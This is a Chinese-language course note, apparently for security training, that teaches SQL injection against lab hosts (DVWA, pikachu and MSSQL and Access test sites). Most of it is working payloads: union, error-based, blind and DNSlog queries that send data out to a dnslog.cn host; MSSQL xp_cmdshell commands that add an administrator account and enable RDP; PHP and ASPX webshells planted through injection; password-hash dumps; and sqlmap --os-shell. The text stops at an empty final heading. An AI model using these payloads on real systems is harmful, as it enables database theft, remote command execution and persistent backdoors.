# **SQL注入**

![1761555791946](images/1761555791946.png)

## **· 什么是SQL注入**

**核心定义**：SQL注入是攻击者通过将恶意的SQL代码**插入**或**“注入”**到应用程序的数据库查询中，从而干扰查询的预设逻辑，执行非授权数据库操作的一种攻击技术。

**根本原因**：当应用程序将**用户输入的数据**与**SQL查询语句的结构**混合在一起，并且没有对用户输入进行充分的验证、过滤或转义时，就会发生SQL注入。

---

## **· SQL注入的流程**

```bash
1，探测SQL注入的点；===【找到SQL注入漏洞】
2，绕过防范机制；   ===【绕过防范机制】
3，发送SQL语句命令；===【注入命令】
4，获取、篡改数据信息 ==【注入成功】
```

---

## **· 探测网站SQL注入漏洞方式**

![image-20240920113340111](images/image-20240920113340111.png)

### 【引号】方式

> 单引号和双引号，为了将参数传递到引号外面，执行SQL语句；

```bash
select * from user where username = 'vso ' and 1 = 1 #' 

$username='vso and 1 = 1 '
```

### 【and 1=1】和【and 1=2】方式

```bash
http://10.0.0.101:99/sql/sql.php?id=3 and 1 = 1  
```

![image-20240920104115193](images/image-20240920104115193.png)

```bash
http://10.0.0.101:99/sql/sql.php?id=3 and 1 = 3
```

![image-20240920104314868](images/image-20240920104314868.png)

### 【xor 1=1】和【xor 1=2】方式

```bash
http://10.0.0.101:99/sql/sql.php?id=3 xor 1 = 1
```

![image-20240920104544606](images/image-20240920104544606.png)

```bash
http://10.0.0.101:99/sql/sql.php?id=3 xor 1 = 3
```

![image-20240920104645162](images/image-20240920104645162.png)

### 【%26】方式

就是&&==and

```bash
http://10.0.0.101:99/sql/sql.php?id=3 %26%26 1=1
```

![image-20240920104923075](images/image-20240920104923075.png)

```bash
http://10.0.0.101:99/sql/sql.php?id=3 %26%26 1=2
```

![image-20240920105026513](images/image-20240920105026513.png)

### 【and  true】和【and false】方式

```bash
http://10.0.0.101:99/sql/sql.php?id=3 and true
```

![image-20240920105210099](images/image-20240920105210099.png)

```bash
http://10.0.0.101:99/sql/sql.php?id=3 and false
```

![image-20240920105245825](images/image-20240920105245825.png)

6，【取模函数】方式

> mod(8,7)in(1) === true
>
> mod(8,7)in(2) === false

```bash
http://10.0.0.101:99/sql/sql.php?id=3%20and%20mod(8,7)in(1)
```

![image-20240920111706524](images/image-20240920111706524.png)

```bash
http://10.0.0.101:99/sql/sql.php?id=3%20and%20mod(8,7)in(2)
```

![image-20240920111744629](images/image-20240920111744629.png)

### 【order by  3】方式

```bash
http://10.0.0.101:99/sql/sql.php?id=3 order by 4
```

![image-20240920112116824](images/image-20240920112116824.png)

```bash
http://10.0.0.101:99/sql/sql.php?id=3 order by 5
```

![image-20240920112306459](images/image-20240920112306459.png)

---

## **· SQL注入页面**

```bash
1，登录、注册页面
2，修改（更新）数据页面
3，留言板页面
4，搜索查询页面
5，删除页面
```

---

## **· SQL注入的点**

> 请求包：
>
> get  == 浏览器上方传参
>
> post == 抓包==修改请求包传参
>
> 请求头 === 【referer】【header】【cookie】【user_agent】

## **· SQL注入的分类`面试题`**

### (1)数值型

![image-20240923094654782](images/image-20240923094654782.png)

### (2)字符串型

```bash
Vince ' and  1=1 #
```

![image-20240923095901695](images/image-20240923095901695.png)

```bash
Vince ' and  1=2 #
```

![image-20240923095945147](images/image-20240923095945147.png)

### (3)搜索型

```bash
select username,id,email from member where username like '%vince%'

Vince%' and 1=1 #
```

![image-20240923101127400](images/image-20240923101127400.png)

```bash
Vince%' or 1=1 #
```

![image-20240923101238094](images/image-20240923101238094.png)

### (4)xx型

```bash
select id,email from member where username=('oldboy') and 1=1 #')

') and 1=1 #
```

![image-20240923104255385](images/image-20240923104255385.png)

```bash
vince') or 1=1 #
```

![image-20240923104350416](images/image-20240923104350416.png)

### (5)http-header注入

![image-20240923104635070](images/image-20240923104635070.png)

```bash
insert httpinfo(userid,ipaddress,useragent,httpaccept,remoteport) values('$is_login_id','$remoteipadd','$useragent','$httpaccept','$remoteport')";
###############################
0x7e   ~
###############################
#登录成功后，bp（burp）抓包；
#把抓到的请求包发给【重发器】
#########################################
#修改请求包中的http头信息（写入数据库的那个）
' or updatexml(1,concat(0x7e,database()),1) or ' 

#查库
```

![image-20240923110119532](images/image-20240923110119532.png)

```bash
#查用户
```

![image-20240923110227729](images/image-20240923110227729.png)

### (6)盲注（没有回显）

#### 布尔型盲注

> p=112
>
> ascii函数

```bash
vince' and ascii(substr(database(),1,1))=112 #

#通过这种方式，一个字符，一个字符的测试数据库䣌名称......很累
```

![image-20240924104628338](images/image-20240924104628338.png)

#### 时间盲注

```bash
Vince ' and  sleep(5) #

#查验，网站是否加载了5秒钟；
#面试题：如果sleep函数被禁用怎么办？？？？
	- 使用：wait_delay '0:0:5'
```

### (7)DNSlog方式解决回显问题

```bash
#原理流程
	1，向服务器提交payload语句：注入的语句信息：
	2，攻击语句会进入数据库执行，生成的结果在web不回显，使用一种方式，提交到DNS服务器当中；
	3，使用的函数：load_file
#场景：
	盲注、无回显的时候就可以使用；
#使用条件：
	1，mysql-5版本以上；
	2，mysql.ini配置文件中：secure_file_priv="" 值为空的时候；
```

#### 修改mysql.ini配置文件

```bash
secure_file_priv=""
```

![image-20240924111851218](images/image-20240924111851218.png)

记得重启数据库

#### dnslog网站生成dns网址

> http://dnslog.cn/

###### ![image-20240924112056819](images/image-20240924112056819.png)

```bash
rencnn.dnslog.cn
```

#### 开始攻击

```bash
http://10.0.0.101:99/sql/sql.php?id=1 and load_file(concat('\\\\',(select database()),'.rencnn.dnslog.cn\\abc'))--+
```

![image-20240924112726276](images/image-20240924112726276.png)



#### DNSlog案例

```bash
Vince' and load_file(concat('\\\\',(select table_name from information_schema.tables where table_schema='pikachu' limit 0,1),'.rencnn.dnslog.cn\\abc'))  #

--+ 就是#
```

![image-20240924113259288](images/image-20240924113259288.png)

![image-20240924113239543](images/image-20240924113239543.png)

### (8)堆叠注入方式

```bash
;  #一起执行多条SQL语句；
```

### (9)宽字节注入

> 开启php的魔术模块

```bash
#条件
	- 开启php的魔术模块；
	- 开启了魔术字符后，php会将符号自动转义（前面加【\】）
#但是：
	- 如果代码为GBK，我们还有方法进行注入；
	- 在'之前，加一个汉字的编码符号；%df 
```

![image-20240924113853268](images/image-20240924113853268.png)

> 查看pikachu编码是不是gbk

![image-20240924114529714](images/image-20240924114529714.png)

```bash
#1， 浏览器注入：\%df' or 1=1 #
#2，burp抓包，重新编写一下（因为被编码了）；

#总结：当服务端开启了php魔术符号模块，的时候，但是，代码的字符集使用了gbk，那么我们可以通过，在引号前，加一个编码的汉字，进行【or或者】方式反向注入；
```

![image-20240924115148440](images/image-20240924115148440.png)

---

## **· 攻击类型**

### 1，union垂直链表查询攻击（找库）

```bash
database()    #当前数据库名
user()        #当前用户
version()     #当前数据库的版本
#########################################################################################################
select username,id,email from member where username like '%zzz%' union select database(),user(),version()
  #zzz%' union select database(),user(),version() #
  #通过union链接查询，获取到目标数据库的：库名、用户名、版本信息；
```

![image-20240923113148230](images/image-20240923113148230.png)

### 2，information_schema视图库攻击(找表)

```bash
#【information_schema】数据库，是mysql数据库，安装启动就默认有的库，我们叫它“视图/元数据库”
#作用：
	- 里面存放了，所有：库信息、表信息、数据信息.....
	- 算是mysql的备份数据库；
#注意：这个【information_schema】数据库，在mysql5.0之后才有，之前是没有的；

zzzzz%' union select table_schema,table_name,3 from information_schema.tables where table_schema='pikachu' #
```

![image-20240923115150914](images/image-20240923115150914.png)

### 3，函数报错注入

> updatexml（XML_document,XPath,new_value）函数
>
> - XML_document：查的目标（随便写，写数字就行）
> - XPath：一个类型，格式；
> - new_value：替换查找到的符合条件的数据（随便写，....）
>
> 面试题：函数报错返回一般使用什么函数？？？
>
> - updatexml（）
> - floor（）
> - extractvalue()   

```bash
0x7e  :~
0x7c  :|
database()  #数据库名称
user()      #当前用户
@@version   #查看数据库当前版本
```

![image-20240924092918979](images/image-20240924092918979.png)

#### · 错误返回数据库版本案例

```bash
kkkk' and updatexml(1,concat(0x7e,(select @@version),0x7e),1)    #
```

![image-20240924093538746](images/image-20240924093538746.png)

#### · 错误返回数据库

```bash
kkkk' and updatexml(1,concat(0x7e,(select database()),0x7e),1)  #
```

![image-20240924093642285](images/image-20240924093642285.png)

#### · 错误返回用户信息

```bash
kkkk' and updatexml(1,concat(0x7e,(select user()),0x7e),1)    #
```

![image-20240924093720955](images/image-20240924093720955.png)

#### · 函数错误返回案例

##### 1，注册错误返回（返回表名）

![image-20240924095258941](images/image-20240924095258941.png)

```bash
#打开burp开始抓包
#将抓取的数据包，发送到【重发器】
```

![image-20240924095413816](images/image-20240924095413816.png)

```mysql
#重发器修改数据（函数注入）

' or updatexml(1,concat(0x7e,(select  table_name  from information_schema.tables where table_schema='pikachu' limit 0,1)),1) or '
```

![image-20240924095952971](images/image-20240924095952971.png)

##### 2，修改错误返回（返回数据库名称）

```bash
' or updatexml(0,concat(0x7e,(select database())),0) or '
```

![image-20240924102722452](images/image-20240924102722452.png)

##### 3，删除错误返回（返回用户信息）

```bash
or updatexml(1,concat(0x7e,database()),1)
```

![image-20240924103656054](images/image-20240924103656054.png)

```bash
or updatexml(1,concat(0x7e,user()),1)
```

![image-20240924103745980](images/image-20240924103745980.png)

---

## **· access数据库手工注入**

### 1，挖sql漏洞

> 就是鼠标点点点页面，查看是否有get请求存在；

![image-20240925092214746](images/image-20240925092214746.png)

```bash
http://10.0.0.101:81/news_view.asp?id=14 and 1=2
```

![image-20240925092344761](images/image-20240925092344761.png)

```bash
http://10.0.0.101:81/news_view.asp?id=14 and 1=1
```

![image-20240925092434590](images/image-20240925092434590.png)

```bash
#其他方式：【灵活运用】
	Vince ' and exists(select * from users )   #
	Vince ' and true   #
```

![image-20240925093053291](images/image-20240925093053291.png)

### 2，爆破数据表名称

```bash
#使用bp抓包，发往【测试器】爆破表名
```

![image-20240925093526515](images/image-20240925093526515.png)

```bash
#去掉默认的变量，进把表明设置为变量
```

![image-20240925093705596](images/image-20240925093705596.png)

```bash
#将table字典中的表明粘贴到有效载荷里
```

![image-20240925093937530](images/image-20240925093937530.png)

![image-20240925093957548](images/image-20240925093957548.png)

```bash
#开始攻击-爆破表名成功
```

![image-20240925094150112](images/image-20240925094150112.png)

### 3，爆破表中的字段

```bash
http://10.0.0.101:81/news_view.asp?id=14 and exists(select password from administrator) #
```

![image-20240925101049775](images/image-20240925101049775.png)

![image-20240925101157114](images/image-20240925101157114.png)

![image-20240925101836563](images/image-20240925101836563.png)

> 至此，表字段，爆破成功！~

### 4，查询表中字段总数

```bash
http://10.0.0.101:81/news_view.asp?id=14 order by 5   #没报错
http://10.0.0.101:81/news_view.asp?id=14 order by 6   #没报错
http://10.0.0.101:81/news_view.asp?id=14 order by 7   #没报错
http://10.0.0.101:81/news_view.asp?id=14 order by 8   #报错了

#证明，一共7个字段；
```

### 5，查具体字段下的信息

```bash
#1，先使用数字，垂直拼接数据表，看页面显示什么数值；
http://10.0.0.101:81/news_view.asp?id=1 union select 1,2,3,4,5,6,7 from administrator
```

![image-20240925102502073](images/image-20240925102502073.png)

```bash
#将能够显示在页面上的数值，替换查出来的表的字段；
http://10.0.0.101:81/news_view.asp?id=1 union select 1,user_name,password,4,id,6,now from administrator
```

![image-20240925102758594](images/image-20240925102758594.png)

![image-20240925102841862](images/image-20240925102841862.png)



### 6，access跨库查询（扩展）

![image-20240925105236148](images/image-20240925105236148.png)

### 7，access偏移注入（扩展）

```bash
#例如：在注入access数据库的时候，我们爆破到了【表名】，但是没有找到字段名的一种解决方法；
```

---

## · mssql（sqlserver）手工注入（sa账号）

### 1，SQLServer账号分类

```bash
#SA用户
	- 就等同于mysql数据库中的root，最高权限管理员；
	- 可以对数据库做任何操作；
#db_owner用户
	- 数据库备份的用户
#public用户
	- 最低权限的用户，但是也能获取数据信息；
	- 一定具有select权限；
```

> 访问aspx环境

![image-20240925111036017](images/image-20240925111036017.png)

> 此时我们不知道登录的账号和密码

![image-20240925111157354](images/image-20240925111157354.png)

### 2，访问1.aspx页面并传参

```bash
#浏览器访问：确定注入点；
	- http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and 1=1
	- http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and 1=2
	- 确定，有注入点，可以注入sql语句；
```

![image-20240925111828665](images/image-20240925111828665.png)

### 3，注入元数据库

> mysql：【information_schema】
>
> sqlserver：【sysobjects】

```bash
#通过exists函数判断，是否存在元数据表
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and exists(select * from sysobjects)
```

![image-20240925112332467](images/image-20240925112332467.png)

### 4，判断是否存在SA账号权限

> sa==sysadmin

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and 1=(select IS_SRVROLEMEMBER('sysadmin'))
```

![image-20240925112618434](images/image-20240925112618434.png)

> 判断成功，有sa权限；

### 5，判断xp_cmdshell是否存在

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and 1=(select count(*) from master.dbo.sysobjects where name = 'xp_cmdshell')
```

![image-20240925113049925](images/image-20240925113049925.png)

> 执行了，没报错，代表有这个扩展程序xp_cmdshell

```bash
#注意：如果判断错误，不存在xp_cmdshell扩展程序，那么，我们手动恢复开启它；
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1; EXEC sp_configure 'show advanced options', 1;RECONFIGURE;EXEC sp_configure 'xp_cmdshell', 1;RECONFIGURE;--
```

![image-20240925113334268](images/image-20240925113334268.png)

### 6，xp_cmdshell创建win2003系统用户

#### · 创建用户

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1; exec master..xp_cmdshell 'net user oldboy23 /add'
```

#### · 给用户管理员组的身份

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1; exec master..xp_cmdshell 'net localgroup administrators oldboy23 /add'
```

![image-20240925114158075](images/image-20240925114158075.png)

![image-20240925114229774](images/image-20240925114229774.png)

### 7，开启3389远程连接

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1;exec master.dbo.xp_regwrite'HKEY_LOCAL_MACHINE','SYSTEM\CurrentControlSet\Control\Terminal Server','fDenyTSConnections','REG_DWORD',0;
```

![image-20240925114443596](images/image-20240925114443596.png)

![image-20240925114518267](images/image-20240925114518267.png)

---

## **· mssql（sqlserver）手工注入（db_owner账号）**

### 1，判断是由有db_owner权限账号

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and 1=(select IS_MEMBER('db_owner'));--

#发现没有报错，证明，存在；
```

![image-20240926093327851](images/image-20240926093327851.png)

### 2，找网站的路径

#### · 报错法

> 只是告诉大家，有这个方法，我们本次报错没显示；

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1'
#有的时候，报错法，sqlserver就会显示代码目录路径
```

![image-20240926093700135](images/image-20240926093700135.png)

#### · 搜索引擎搜索漏洞路径法

```bash
#google浏览器
site: oldboyedu.com intext:error
```

#### · xp_cmdshell扩展程序查找代码路径方法

> 实际上：
>
> 1，先创建一个表；
>
> 2，再使用xp_cmdshell查代码路径，写入数据表；
>
> 3，查数据表就能查到了；

```bash
#1，创建一个black表（先删除，再创建）
10.0.0.101:82/sqlserver/1.aspx?xxser=1;drop table black;create table black(result varchar(7996) null,id int not null identity(1,1))--
```

![image-20240926094737098](images/image-20240926094737098.png)

![image-20240926094842000](images/image-20240926094842000.png)

```bash
#2，使用xp_cmdshell查找一致的代码路径，写入到刚刚创建的black表中

http://10.0.0.101:82/sqlserver/1.aspx?xxser=1; insert into black exec master..xp_cmdshell 'dir /s c:\1.aspx'--
```

![image-20240926095110878](images/image-20240926095110878.png)

#### · 网页获取路径信息

> 一个id一个id的试，直到显示路径为止；
>
> 注意：一定要在低版本浏览器；否则不显示

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and (select result from black where id=1)>0--
```

![image-20240926095610288](images/image-20240926095610288.png)

### 3，写一句话木马

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1;exec master..xp_cmdshell 'Echo "<%@ Page Language="Jscript"%><%eval(Request.Item["123"],"unsafe");%>" >> c:\iis-xxser.com--wwwroot\sqlserver\muma.aspx'--
```

![image-20240926095908802](images/image-20240926095908802.png)

![image-20240926095931589](images/image-20240926095931589.png)

### 4，中国菜刀工具攻击

```bash
#访问木马文件
```

![image-20240926100429472](images/image-20240926100429472.png)

![image-20240926100505690](images/image-20240926100505690.png)

### 5，另一种攻击方式

> 差异备份工具攻击

![image-20240926100736696](images/image-20240926100736696.png)

![image-20240926100904859](images/image-20240926100904859.png)

![image-20240926100925906](images/image-20240926100925906.png)

![image-20240926101030351](images/image-20240926101030351.png)

![image-20240926101043489](images/image-20240926101043489.png)

---

## **· mssql（sqlserver）手工注入（public账号）**

> public用户是sqlserser一定存在的用户不需要查

### 1，获取数据库名称

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and db_name()=0--
```

![image-20240926103757412](images/image-20240926103757412.png)

### 2，获取表名和首字段名

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 having 1=1
```

![image-20240926104009497](images/image-20240926104009497.png)

### 3，获取其他字段

> 获取下一个字段

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 group by admin.id having 1=1--
```

![image-20240926104321480](images/image-20240926104321480.png)

> 再获取下一个的下一个字段

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 group by admin.id,admin.name having 1=1--
```

![image-20240926104426280](images/image-20240926104426280.png)

### 4，获取字段对应的数据信息

> 使用低版本浏览器，进行数据类型转换的方式，使其报错，就会显示报错对应的字段；

```bash
http://10.0.0.101:82/sqlserver/1.aspx?xxser=1 and (select top 1 isnull(cast([id] as nvarchar(4000)),char(32))%2bchar(94)%2bisnull(cast([name] as nvarchar(4000)),char(32))%2bchar(94)%2bisnull(cast([password] as nvarchar(4000)),char(32)) from [testdb]..[admin] where 1=1 and id not in (select top 0 id from [testdb]..[admin] where 1=1 group by id))%3E0 and 1=1
```

![image-20240926104817877](images/image-20240926104817877.png)

> 至此，账号密码破解成功，登录即可

![image-20240926104924947](images/image-20240926104924947.png)

---

## · MySQL手工注入

### 1，先把环境准备好

```bash
admin
password
```

> 安全级别调低

![image-20240926114710300](images/image-20240926114710300.png)

> 关闭（勾选掉）php的魔术符号参数

![image-20240926114852448](images/image-20240926114852448.png)

![image-20240926114953491](images/image-20240926114953491.png)

### 2，手工注入

#### · 探测数据表的字段数量

> order by

```bash
http://10.0.0.101:99/DVWA-master/vulnerabilities/sqli/?id=1' order by 2 -- +&Submit=Submit#

#一个一个试，到order by 3的时候报错了，说明只有两个字段；
```

![image-20240926150838077](images/image-20240926150838077.png)

#### · 获取数据库信息

> 用户、库名、版本

```bash
http://10.0.0.101:99/DVWA-master/vulnerabilities/sqli/?id=1' union select user(),version()-- +&Submit=Submit#
```

![image-20240926151207206](images/image-20240926151207206.png)

#### · 获取mysql所有数据库

> information_schema

```bash
http://10.0.0.101:99/DVWA-master/vulnerabilities/sqli/?id=1' union select 6,group_concat(schema_name) from information_schema.schemata+--+&Submit=Submit#
```

![image-20240926151802273](images/image-20240926151802273.png)

#### · 获取当前数据库所有表名称

```bash
http://10.0.0.101:99/DVWA-master/vulnerabilities/sqli/?id=1' union select 9,group_concat(table_name) from information_schema.tables where table_schema=database()+--+&Submit=Submit#
```

![image-20240926152126859](images/image-20240926152126859.png)

```
guestbook
users
```

#### · 获取数据表所有字段信息

```bash
http://10.0.0.101:99/DVWA-master/vulnerabilities/sqli/?id=1' union select 9,group_concat(column_name) from information_schema.columns where table_name='users'+--+&Submit=Submit#

######
如果查本表的表名被过滤，可以将表名编码成16进制使用；
```

![image-20240926152501368](images/image-20240926152501368.png)

#### · 获取表数据内容

```bash
http://10.0.0.101:99/DVWA-master/vulnerabilities/sqli/?id=1' union select 1,group_concat(user_id,0x7c,first_name,0x7c,last_name,0x7c,user,0x7c,password,0x7c,avatar,0x7c) from users+--+&Submit=Submit
```

![image-20240926152803440](images/image-20240926152803440.png)

```bash
Surname: 
1|admin |admin  |admin  |5f4dcc3b5aa765d61d8327deb882cf99|/hackable/users/admin.jpg|
2|Gordon|Brown  |gordonb|e99a18c428cb38d5f260853678922e03|/hackable/users/gordonb.jpg|
3|Hack  |Me     |1337   |8d3533d75ae2c3966d7e0d4fcc69216b|/hackable/users/1337.jpg|
4|Pablo |Picasso|pablo  |0d107d09f5bbe40cade3de5c71e9e9b7|/hackable/users/pablo.jpg|
5|Bob   |Smith  |smithy |5
```

![image-20240926152940900](images/image-20240926152940900.png)

### 3，案例：mysql注入写入一句话木马

#### · mysql注入的前提条件（面试题）

```bash
#1,需要知道你的代码目录的路径；
	nginx服务	    配置文件nginx.conf   
		linux中：/etc/nginx/nginx.conf  ==>> /etc/nginx/conf.d/***.conf
		
	apache服务    配置文件httpd.conf
		linux中：/etc/httpd/conf/httpd.conf 
		windows中: d:\APACHE\apache2\conf\httpd.conf 
		
	IIS服务       配置文件MetaBase.XML
		windows中：c:\windows\system32\inetsrv\MetaBase.XML
#2,root管理员权限
#3，secure_file_priv=""  #为空
```

#### · iis服务注入

> MetaBase.XML获取代码目录

```bash
http://10.0.0.101:99/DVWA-master/vulnerabilities/sqli/?id=1' union select 3,load_file('c:\\windows\\system32\\inetsrv\\MetaBase.XML')+--+&Submit=Submit
```

![image-20240926160912334](images/image-20240926160912334.png)

> 右键，查看源码

![image-20240926161034773](images/image-20240926161034773.png)

#### · php注入

> 假设我们已经知道了代码目录：C:\phpStudy\WWW

```bash
http://10.0.0.101:99/DVWA-master/vulnerabilities/sqli/?id=1' union select "<?php @eval($_POST['123']);?>",2 into outfile "C:\\phpStudy\\WWW\\123.php"+--+&Submit=Submit
```

![image-20240926161432264](images/image-20240926161432264.png)

![image-20240926161503770](images/image-20240926161503770.png)

> 中国菜刀......

![image-20240926161624278](images/image-20240926161624278.png)

![image-20240926161636500](images/image-20240926161636500.png)

---

## **· SQLmap工具（全文背诵）**

### 1，环境准备

#### · 安装python2.7

> python多版本共存
>
> 之前课程已经带大家安装过py3版本，本次我们再次安装2.7.9版本，让两个版本共存；
>
> py安装包下载地址：python.org

![image-20240927084416517](images/image-20240927084416517.png)

> 一顿安装后，配置环境变量Path

![image-20240927085042999](images/image-20240927085042999.png)

> 修改python执行文件名称

![image-20240927085240150](images/image-20240927085240150.png)

```bash
#此时前往cmd下，测试多版本使用python
```

![image-20240927085330926](images/image-20240927085330926.png)

#### · 进入sqlmap工具终端

![image-20240927083707430](images/image-20240927083707430.png)

> sqlmap当前目录下进入cmd

![image-20240927090512714](images/image-20240927090512714.png)

![image-20240927090531968](images/image-20240927090531968.png)

### 2，【-u】指定url注入

> -u ：url的意思，一般来讲就是【get请求】的意思；

```bash
sqlmap>python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1

.....
#探测到是mysql数据库，问你，你还是用其他的payload码？？ 我们不用；
heuristic (parsing) test showed that the back-end DBMS could be 'MySQL'. Do you want to skip test payloads specific for other DBMSes? [Y/n] n
#你的注入级别和风险值默认都是1，问你改不改了？？？ 我们不改；
do you want to include all tests for 'MySQL' extending provided level (1) and risk (1)? [Y/n] n
#已经找到注入点了的漏洞了，问你，还找别的吗？我们不继续了；
GET parameter 'id' is vulnerable. Do you want to keep testing the others (if any)? [y/N] N
```

![image-20240927093824787](images/image-20240927093824787.png)

### 3，【-r】read读文件注入参数

> 一般来讲是post请求注入

#### · 准备环境

> 先把php的sql注入代码承接的请求改成request（get、post都承接）

![image-20240927094118589](images/image-20240927094118589.png)

> 浏览器访问sql注入代码，bp抓包，抓包后，将get请求修改成post请求
>
> - 右键请求，变更请求方式

![image-20240927094428619](images/image-20240927094428619.png)

#### · 将post请求数据包写入本地文件

```bash
#复制请求包，粘贴到本地的一个文件中（比如：d:\1.txt）

POST /sql/sql.php HTTP/1.1
Host: 10.0.0.101:99
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=4ejb2bod80hmvg6dc5nsh9i4v5
Connection: close
Content-Type: application/x-www-form-urlencoded
Content-Length: 4

id=1
```

![image-20240927094637148](images/image-20240927094637148.png)

#### · sqlmap开始探测注入

```bash
python2 sqlmap.py -r d:\1.txt --level 2
```

![image-20240927094856065](images/image-20240927094856065.png)

### 4，【--level】【--risk】参数

```bash
--level  数值   #注入级别设置（默认1）区间1-5
	· 参数>=2   #cookie注入
	· 参数>=3   #其他请求头注入：user_agent\referer

--risk  数值    #默认值1，区间1-3；风险值设置；
	· 参数2   #增加使用事件的语句；
	· 参数3   #增加or语句的sql注入；
```

### 5，post请求cookie注入案例

#### · 把php调成低版本

```bash
#因为cookie注入，需要低版本php才能使用
```

#### · bp抓包改包

```bash
#浏览器访问sql注入的代码，bp抓包，修改请求方式为post，发给重发器，将id值移动到cookie字段中（记得加分号）
#发送测试下，访问是否成功；
```

![image-20240927103153848](images/image-20240927103153848.png)

#### · 将数据包写入文件

![image-20240927105205490](images/image-20240927105205490.png)

### · sqlmap注入

```bash
python2 sqlmap.py -r d:\1.txt --level 3
```

![image-20240927105413022](images/image-20240927105413022.png)

### 6，【-v】显示过程

```bash
#参数区间0-6
	0 #只显示python的报错信息
	1 #默认值，显示基本信息和警告信息；
	2 #同时显示debug
	3 #显示注入时使用的payload
	4 #显示注入时使用的http请求包
	5 #显示注入时返回的http响应包
	6 #显示http请求响应的页面
```

![image-20240927110402468](images/image-20240927110402468.png)

### 7，【-p】指定注入的参数

```bash
python2 sqlmap.py -r d:\1.txt -p id
```

### 8，【--threads】指定线程数

```bash
#默认是10，数量越大，速度越快；
python2 sqlmap.py -r d:\1.txt --level 5 --threads 20

#output目录，是注入的结果信息列表；
```

### 9，【-batch-smart】智能判断（禁用！）

```bash
#生产环境禁用，非常危险；禁用！！！！！
	· 会把素有数据信息拉去下来；
```

### 10，【-m】批量注入（多个网站）

> 将两（多）个需要注入的网站地址，分行写入文件中

![image-20240927111756796](images/image-20240927111756796.png)

> 使用sqlmap执行

```bash
python2 sqlmap.py -m d:\2.txt
```

![image-20240927112255428](images/image-20240927112255428.png)

### 11，【--mobile】模拟测试移动端环境

```bash
python2 sqlmap.py -r d:\1.txt --mobile
```

### 12，【--dbs】获取当前所有数据库名称

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --dbs
```

![image-20240927115140444](images/image-20240927115140444.png)

### 13，【--current-db】获取当前使用的数据库名

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --current-db
```

![image-20240927115343536](images/image-20240927115343536.png)

### 14，【--current-user】获取当前链接的用户

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --current-user
```

![image-20240927115446041](images/image-20240927115446041.png)

### 15，【--is-dba】判断当前用户是否为管理员权限

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --is-dba
```

![image-20240927115612997](images/image-20240927115612997.png)

### 16，【--users】获取数据库所有用户

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --users
```

![image-20240927150510634](images/image-20240927150510634.png)

### 17，【--tables -D 数据库名】获取数据库中的所有表

```bash\
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --tables -D sql
```

![image-20240927150715172](images/image-20240927150715172.png)

### 18，【--columns -T 表名 -D 库名】获取数据表中字段

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1  --columns -T user -D sql
```

![image-20240927150853833](images/image-20240927150853833.png)

### 19，【-T 表名 -C 字段,字段...  --dump】获取数据信息

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1  -T user -C id,username,password  --dump
```

![image-20240927151414964](images/image-20240927151414964.png)

20，【--force-ssl】跑https网站

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1  -T user -C id,username,password  --dump  --force-ssl
```

### 21，【--file-read】读取目标服务器文件

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --file-read c:\\3.txt
```

![image-20240927151714840](images/image-20240927151714840.png)

![image-20240927152224568](images/image-20240927152224568.png)

### 22，【--os-shell】进入对方服务器shell(非常重要)

#### · 案例

> 提醒：老版本php不好使；

```bash
python2 sqlmap.py -u http://10.0.0.101:99/sql/sql.php?id=1 --os-shell
.....
please..... to try to upload the agent inside the possible document: C:\phpStudy\WWW\1.txt
```

![image-20240927154504418](images/image-20240927154504418.png)

```bash
#此时查看php代码吗目录，生成了两个php结尾的文件
```

![image-20240927154634327](images/image-20240927154634327.png)

```bash
#浏览器访问这个文件
```

![image-20240927154832348](images/image-20240927154832348.png)

```bash
#上传木马文件
```

![image-20240927155030150](images/image-20240927155030150.png)

```bash
#浏览器访问刚刚上传的木马文件
```

![image-20240927155122160](images/image-20240927155122160.png)

#### · 原理（全文背诵）

```bash
#--os-shell参数的工作原理；
	1，目的：开启一个目标主机的shell；
	2，他的原理是，利用sql注入漏洞，上传一个含有shell的脚本到目标服务器，并执行这个shell脚本生成一个新的shell终端
	3，执行成功--os-shell的条件：
		· 目标网站有sql注入点；
		· 数据库用户剧本足够的权限，能执行外部命令；
		· 目标服务器，安装了数据库的解释器（客户端），并允许执行外部的脚本；
	4，它的操作步骤是：
		· 确认url可被注入
		· 执行sqlmap的--os-shell参数
		· 选择是反向还是正向链接；
		· 选择一个本地或者远程的payload；
		· 等待执行成功；
```

### 23，将本地文件上传到目标服务器

